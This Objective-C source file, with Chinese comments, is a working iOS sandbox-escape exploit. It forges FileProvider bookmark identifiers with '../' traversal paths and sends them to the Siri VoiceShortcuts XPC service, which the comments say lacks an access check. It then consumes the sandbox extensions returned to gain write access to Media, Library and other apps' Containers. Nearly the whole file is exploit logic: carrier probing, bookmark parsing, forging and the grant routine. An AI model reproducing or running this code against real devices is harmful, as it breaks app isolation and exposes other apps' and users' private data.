//
//  blob_swap.m
//  改自 rooootdev/blobswap（GPL-3.0-or-later，作者 ruter）
//  漏洞：hotd0g，Simon Münch (lostfnm)，GPL-3.0-or-later
//
//  思路：siriactionsd 的 XPC 方法 resolveBookmarkData:completion: 缺少
//  VCAccessSpecifier 检查，会跟随调用方伪造的书签，把
//  com.apple.mobileslideshow.PhotosFileProvider 的 item 换成
//  ../../../../Data/Application/... 之类的穿越路径，然后给一条
//  指向照片容器之外的真实路径的沙箱扩展。
//
//  和上游的区别：载体（carrier）不再只认 iCloud 云盘，按
//  ①用户选过的文件夹 ②本 App 自己的 Documents ③iCloud 云盘
//  ④Mobile Documents 根 依次尝试；每个候选都先 resolve 一次并 consume
//  它的 scope，把 FileProvider 域激活，再拿它的 blob 去伪造。
//

#include <dlfcn.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/stat.h>
#include <unistd.h>
#include <libkern/OSByteOrder.h>

extern int64_t sandbox_extension_consume(const char *token);

#import <Foundation/Foundation.h>
#import "blob_swap.h"
#import "bookmark.h"

@class FPSandboxingURLWrapper;

@protocol bs_voice_shortcuts <NSObject>
- (void)resolveBookmarkData:(NSData *)data
                 completion:(void (^)(FPSandboxingURLWrapper *, NSData *, NSError *))reply;
@end

static NSMutableString *g_log = nil;
static NSXPCConnection *g_conn;
static id<bs_voice_shortcuts> g_proxy;

static NSString *const kCarrierPref = @"scw.hotd0g.carrier";

static void bs_log(const char *fmt, ...) __attribute__((format(printf, 1, 2)));
static void bs_log(const char *fmt, ...) {
    va_list args;
    va_start(args, fmt);
    char *buf = NULL;
    vasprintf(&buf, fmt, args);
    va_end(args);
    if (!buf) return;
    @synchronized ([NSNull null]) {
        if (!g_log) g_log = [NSMutableString new];
        [g_log appendFormat:@"%s", buf];
    }
    free(buf);
}

const char *bs_get_log(void) {
    @synchronized ([NSNull null]) {
        return g_log ? g_log.UTF8String : "";
    }
}

void bs_clear_log(void) {
    @synchronized ([NSNull null]) {
        g_log = [NSMutableString new];
    }
}

#pragma mark - XPC

/// XPC 被系统打断过（错误 4097 = 没有 com.apple.developer.siri）：本进程内不再重试，省时间
static bool g_xpc_dead = false;
bool bs_xpc_dead(void) { return g_xpc_dead; }

static bool bs_connect(void) {
    if (g_proxy) return true;

    dlopen("/System/Library/PrivateFrameworks/VoiceShortcuts.framework/VoiceShortcuts", RTLD_NOW);
    Protocol *protocol = NSProtocolFromString(@"VCVoiceShortcutManagerXPCInterface");
    if (!protocol) {
        bs_log("(hd) protocol unavailable\n");
        return false;
    }

#pragma clang diagnostic push
#pragma clang diagnostic ignored "-Warc-performSelector-leaks"
    g_conn = [[NSXPCConnection alloc] performSelector:NSSelectorFromString(@"initWithMachServiceName:options:")
                                           withObject:@"com.apple.siri.VoiceShortcuts.xpc"
                                           withObject:nil];
#pragma clang diagnostic pop

    if (!g_conn) {
        bs_log("(hd) cannot create xpc connection\n");
        return false;
    }

    g_conn.remoteObjectInterface = [NSXPCInterface interfaceWithProtocol:protocol];
    g_conn.invalidationHandler = ^{ g_xpc_dead = true; bs_log("(hd) xpc invalidated\n"); };
    g_conn.interruptionHandler = ^{ g_xpc_dead = true; bs_log("(hd) xpc interrupted\n"); };
    [g_conn resume];

    g_proxy = [g_conn remoteObjectProxyWithErrorHandler:^(NSError *e) {
        if (e.code == 4097) g_xpc_dead = true;
        bs_log("(hd) xpc error %s (%ld)\n", e.domain.UTF8String, (long)e.code);
    }];

    bs_log("(hd) connected to VoiceShortcuts\n");
    return g_proxy != nil;
}

static bool bs_resolve(NSData *bookmark, NSString **outPath, NSData **outScope) {
    if (!bs_connect()) return false;

    __block FPSandboxingURLWrapper *wrapper = nil;
    __block NSError *err = nil;
    dispatch_semaphore_t sema = dispatch_semaphore_create(0);

    [g_proxy resolveBookmarkData:bookmark completion:^(FPSandboxingURLWrapper *w, NSData *unused, NSError *e) {
        wrapper = w;
        err = e;
        dispatch_semaphore_signal(sema);
    }];

    // 2 秒就够判断：没 siri 权限时这条 XPC 一定回 4097，别让用户干等 10 秒
    if (dispatch_semaphore_wait(sema, dispatch_time(DISPATCH_TIME_NOW, 2 * NSEC_PER_SEC))) {
        bs_log("(hd) resolve timed out\n");
        return false;
    }
    if (!wrapper) {
        bs_log("(hd) resolve refused: %s (%ld)\n",
               (err.localizedDescription ?: @"nil").UTF8String, (long)err.code);
        return false;
    }

    @try {
        id obj = wrapper;
        if (outPath) *outPath = [[obj valueForKey:@"url"] path];
        if (outScope) *outScope = [obj valueForKey:@"scope"];
    } @catch (NSException *x) {
        bs_log("(hd) wrapper inspect failed: %s\n", x.reason.UTF8String);
        return false;
    }
    return true;
}

static int64_t bs_consume(NSData *scope) {
    if (!scope.length) return -1;
    NSMutableData *token = [scope mutableCopy];
    uint8_t nul = 0;
    [token appendBytes:&nul length:1];
    return sandbox_extension_consume(token.bytes);
}

#pragma mark - carrier

static uint32_t bs_read32(NSData *d, NSUInteger off, BOOL *ok) {
    if (off + 4 > d.length) { *ok = NO; return 0; }
    uint32_t v; [d getBytes:&v range:NSMakeRange(off, 4)];
    return OSSwapLittleToHostInt32(v);
}

static uint32_t bs_key_off(NSData *d, NSUInteger header, uint32_t wanted) {
    BOOL ok = true;
    uint32_t toc = bs_read32(d, header, &ok);
    for (int chain = 0; toc && ok && chain < 8; chain++) {
        NSUInteger base = header + toc;
        uint32_t count = bs_read32(d, base + 16, &ok);
        uint32_t next = bs_read32(d, base + 12, &ok);
        if (!ok || count > 256) break;
        for (uint32_t i = 0; i < count; i++) {
            NSUInteger e = base + 20 + i * 12;
            uint32_t key = bs_read32(d, e, &ok), off = bs_read32(d, e + 4, &ok);
            if (!ok) break;
            if (key == wanted) return off;
        }
        toc = next;
    }
    return UINT32_MAX;
}

/// 从书签里抠出 FileProvider 标识 fp:/<blob>/<provider>/<domain>/<item> 的 blob
static NSString *bs_blob_from(NSData *bookmark) {
    if (bookmark.length < 32) return nil;
    BOOL ok = true;
    uint32_t header = bs_read32(bookmark, 12, &ok);
    if (!ok) return nil;
    uint32_t offset = bs_key_off(bookmark, header, 0x2070);
    if (offset == UINT32_MAX) return nil;

    NSUInteger base = header + offset;
    uint32_t len = bs_read32(bookmark, base, &ok);
    if (!ok || base + 8 + len > bookmark.length) return nil;

    NSString *idStr = [[NSString alloc] initWithBytes:(const uint8_t *)bookmark.bytes + base + 8
                                               length:len encoding:NSUTF8StringEncoding];
    NSArray<NSString *> *parts = [idStr componentsSeparatedByString:@"/"];
    if (parts.count < 4 || parts[1].length < 8) return nil;
    return parts[1];
}

static NSArray<NSString *> *bs_candidates(void) {
    NSMutableArray *out = [NSMutableArray array];
    NSString *saved = [NSUserDefaults.standardUserDefaults stringForKey:kCarrierPref];
    if (saved.length) [out addObject:saved];

    NSArray *docs = NSSearchPathForDirectoriesInDomains(NSDocumentDirectory, NSUserDomainMask, YES);
    if (docs.count) [out addObject:docs.firstObject];

    [out addObject:@"/private/var/mobile/Library/Mobile Documents/com~apple~CloudDocs"];
    [out addObject:@"/private/var/mobile/Library/Mobile Documents"];
    return out;
}

/// 找一个可用载体：返回它的书签，blob 通过指针带回
static NSData *bs_find_carrier(NSString **outBlob) {
    for (NSString *path in bs_candidates()) {
        if (bs_xpc_dead()) {
            bs_log("(hd) xpc dead, stop probing\n");
            break;
        }
        if (![NSFileManager.defaultManager fileExistsAtPath:path]) continue;

        NSError *e = nil;
        NSData *bm = [[NSURL fileURLWithPath:path] bookmarkDataWithOptions:0
                                    includingResourceValuesForKeys:nil
                                                     relativeToURL:nil
                                                             error:&e];
        if (!bm.length) {
            bs_log("(hd) carrier skip %s (%s)\n", path.lastPathComponent.UTF8String,
                   (e.localizedDescription ?: @"?").UTF8String);
            continue;
        }

        NSString *blob = bs_blob_from(bm);
        if (!blob) {
            bs_log("(hd) carrier %s has no fp id\n", path.lastPathComponent.UTF8String);
            continue;
        }

        // 先把自己 resolve 一次并 consume，把 FileProvider 域激活（iOS 18/27 需要）
        NSString *resolved = nil;
        NSData *scope = nil;
        if (bs_resolve(bm, &resolved, &scope)) {
            int64_t h = bs_consume(scope);
            bs_log("(hd) carrier %s scope=%lu handle=%lld\n", path.lastPathComponent.UTF8String,
                   (unsigned long)scope.length, (long long)h);
        } else {
            bs_log("(hd) carrier %s resolve failed\n", path.lastPathComponent.UTF8String);
            continue;
        }

        bs_log("(hd) carrier ready: %s\n", path.UTF8String);
        if (outBlob) *outBlob = blob;
        return bm;
    }
    return nil;
}

bool bs_has_carrier(void) {
    return bs_find_carrier(NULL) != nil;
}

/// 把每个候选载体的检查结果打出来，用于界面上的「诊断」
const char *bs_carrier_report(void) {
    NSMutableString *r = [NSMutableString string];
    [r appendFormat:@"xpc: %s\n", bs_connect() ? "connected" : "FAILED"];

    for (NSString *path in bs_candidates()) {
        BOOL exists = [NSFileManager.defaultManager fileExistsAtPath:path];
        [r appendFormat:@"- %s exists=%d", path.UTF8String, exists];
        if (!exists) { [r appendString:@"\n"]; continue; }

        NSError *e = nil;
        NSData *bm = [[NSURL fileURLWithPath:path] bookmarkDataWithOptions:0
                                    includingResourceValuesForKeys:nil
                                                     relativeToURL:nil
                                                             error:&e];
        [r appendFormat:@" bm=%lu", (unsigned long)bm.length];
        NSString *blob = bm.length ? bs_blob_from(bm) : nil;
        [r appendFormat:@" blob=%s", blob ? "yes" : "no"];
        if (!bm.length) {
            [r appendFormat:@" err=%@", e.localizedDescription ?: @"?"];
            [r appendString:@"\n"];
            continue;
        }
        NSString *url = nil;
        NSData *scope = nil;
        BOOL ok = bs_resolve(bm, &url, &scope);
        [r appendFormat:@" resolve=%d scope=%lu\n", ok,
         (unsigned long)scope.length];
    }
    return r.UTF8String;
}

bool bs_save_carrier(const char *path) {
    if (!path) return false;
    NSString *p = [NSString stringWithUTF8String:path];
    NSError *e = nil;
    NSData *bm = [[NSURL fileURLWithPath:p] bookmarkDataWithOptions:0
                                includingResourceValuesForKeys:nil
                                                 relativeToURL:nil
                                                         error:&e];
    if (!bm.length || !bs_blob_from(bm)) {
        bs_log("(hd) picked folder unusable: %s\n", (e.localizedDescription ?: @"no fp id").UTF8String);
        return false;
    }
    [NSUserDefaults.standardUserDefaults setObject:p forKey:kCarrierPref];
    bs_log("(hd) carrier saved: %s\n", p.UTF8String);
    return bs_find_carrier(NULL) != nil;
}

#pragma mark - grant

/// Containers/Media/Library 下的绝对路径 → PhotosFileProvider item 的相对穿越路径
static NSString *bs_relative(NSString *target) {
    NSString *media = @"/private/var/mobile/Media";
    NSString *library = @"/private/var/mobile/Library";
    NSString *containers = @"/private/var/mobile/Containers";

    if ([target isEqualToString:media] || [target hasPrefix:[media stringByAppendingString:@"/"]]) {
        return [@"../../../../../Media" stringByAppendingString:
                target.length > media.length ? [target substringFromIndex:media.length] : @""];
    }
    if ([target isEqualToString:library] || [target hasPrefix:[library stringByAppendingString:@"/"]]) {
        return [@"../../../../../Library" stringByAppendingString:
                target.length > library.length ? [target substringFromIndex:library.length] : @""];
    }
    if ([target hasPrefix:[containers stringByAppendingString:@"/"]]) {
        return [@"../../../../" stringByAppendingString:[target substringFromIndex:containers.length + 1]];
    }
    return nil;
}

bool bs_grant(const char *target_cstr) {
    if (!target_cstr) return false;
    NSString *target = [NSString stringWithUTF8String:target_cstr];
    if (!target.length) return false;

    int before = access(target.fileSystemRepresentation, W_OK);
    bs_log("\n(hd) target=%s writable=%s\n", target.UTF8String, before == 0 ? "true" : "false");
    if (before == 0) return true;

    NSString *relative = bs_relative(target);
    if (!relative) {
        bs_log("(hd) target outside Containers/Media/Library\n");
        return false;
    }
    if (!bs_connect()) return false;

    NSString *blob = nil;
    NSData *carrier = bs_find_carrier(&blob);
    if (!carrier) {
        bs_log("(hd) no carrier\n");
        return false;
    }

    NSString *fpid = [NSString stringWithFormat:
                      @"fp:/%@/com.apple.mobileslideshow.PhotosFileProvider//%@", blob, relative];
    bs_log("(hd) forged fpid=%s\n", fpid.UTF8String);

    uint8_t *forged_bytes = NULL;
    size_t forged_len = 0;
    if (!bm_replace_fpid(carrier.bytes, carrier.length, fpid.UTF8String, &forged_bytes, &forged_len)) {
        bs_log("(hd) forge failed\n");
        return false;
    }
    NSData *forged = [NSData dataWithBytes:forged_bytes length:forged_len];
    free(forged_bytes);

    NSString *resolved = nil;
    NSData *scope = nil;
    if (!bs_resolve(forged, &resolved, &scope)) {
        bs_log("(hd) forged resolve failed\n");
        return false;
    }

    int64_t handle = bs_consume(scope);
    bs_log("(hd) resolved=%s scope=%lu handle=%lld\n",
           (resolved ?: @"?").UTF8String, (unsigned long)scope.length, (long long)handle);

    int after = access(target.fileSystemRepresentation, W_OK);
    bs_log("(hd) target writable after=%s\n", after == 0 ? "true" : "false");
    return after == 0;
}
